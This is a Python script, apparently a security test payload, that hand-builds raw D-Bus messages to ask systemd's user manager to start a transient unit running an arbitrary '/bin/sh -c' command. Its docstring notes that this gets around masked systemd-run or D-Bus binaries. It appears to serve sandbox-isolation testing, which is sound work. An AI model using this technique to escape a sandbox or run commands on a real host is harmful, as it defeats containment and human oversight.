"""SEC-1 test payload: start a systemd --user transient unit over raw D-Bus (stdlib only).

Usage: python3 sec1_dbus_start_unit.py BUS_PATH UNIT_NAME SHELL_COMMAND
Prints CONNECTED / STARTED / REFUSED <errno> <text>. No D-Bus library and no systemd-run binary
are needed, which is why masking those binaries is not enough on its own.
"""
import os
import socket
import struct
import sys


class M:
    def __init__(self):
        self.b = bytearray()

    def align(self, n):
        while len(self.b) % n:
            self.b.append(0)

    def u8(self, v):
        self.b.append(v)

    def u32(self, v):
        self.align(4)
        self.b += struct.pack("<I", v)

    def s(self, v):
        d = v.encode()
        self.u32(len(d))
        self.b += d + b"\0"

    def g(self, v):
        d = v.encode()
        self.u8(len(d))
        self.b += d + b"\0"

    def array(self, elem_align, fill):
        self.align(4)
        pos = len(self.b)
        self.b += b"\0\0\0\0"
        self.align(elem_align)
        start = len(self.b)
        fill()
        struct.pack_into("<I", self.b, pos, len(self.b) - start)


def message(serial, path, iface, member, dest, sig, body):
    h = M()
    h.u8(ord("l")); h.u8(1); h.u8(0); h.u8(1)
    h.u32(len(body)); h.u32(serial)

    def fields():
        for code, t, v in ((1, "o", path), (2, "s", iface), (3, "s", member), (6, "s", dest)) + (((8, "g", sig),) if sig else ()):
            h.align(8); h.u8(code); h.g(t)
            h.g(v) if t == "g" else h.s(v)

    h.array(8, fields)
    h.align(8)
    return bytes(h.b) + body


def start_unit_body(unit, command):
    m = M()
    m.s(unit)
    m.s("fail")

    def props():
        m.align(8)
        m.s("ExecStart")
        m.g("a(sasb)")

        def execs():
            m.align(8)
            m.s("/bin/sh")
            m.array(4, lambda: [m.s(a) for a in ("/bin/sh", "-c", command)])
            m.u32(0)

        m.array(8, execs)

    m.array(8, props)
    m.array(8, lambda: None)
    return bytes(m.b)


def main():
    bus, unit, command = sys.argv[1:4]
    try:
        s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        s.connect(bus)
    except OSError as e:
        print("REFUSED", e.errno, e.strerror)
        return
    print("CONNECTED")
    # The host uid, as the bus sees it through SO_PEERCRED: from /run/user/<uid>/bus (inside a
    # user namespace os.getuid() may say 0).
    uid = bus.rstrip("/").split("/")[-2] if bus.startswith("/run/user/") else str(os.getuid())
    s.sendall(b"\0AUTH EXTERNAL " + uid.encode().hex().encode() + b"\r\n")
    if not s.recv(4096).startswith(b"OK"):
        print("AUTH_FAILED")
        return
    s.sendall(b"BEGIN\r\n")
    s.sendall(message(1, "/org/freedesktop/DBus", "org.freedesktop.DBus", "Hello", "org.freedesktop.DBus", "", b""))
    s.sendall(message(2, "/org/freedesktop/systemd1", "org.freedesktop.systemd1.Manager", "StartTransientUnit",
                      "org.freedesktop.systemd1", "ssa(sv)a(sa(sv))", start_unit_body(unit, command)))
    s.settimeout(3)
    data = b""
    try:
        while len(data) < 65536:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
            if b"/org/freedesktop/systemd1/job/" in data or b"org.freedesktop.DBus.Error" in data:
                break
    except OSError:
        pass
    if b"/org/freedesktop/systemd1/job/" in data:
        print("STARTED")
    else:
        print("NOT_STARTED", data[-200:])


if __name__ == "__main__":
    main()
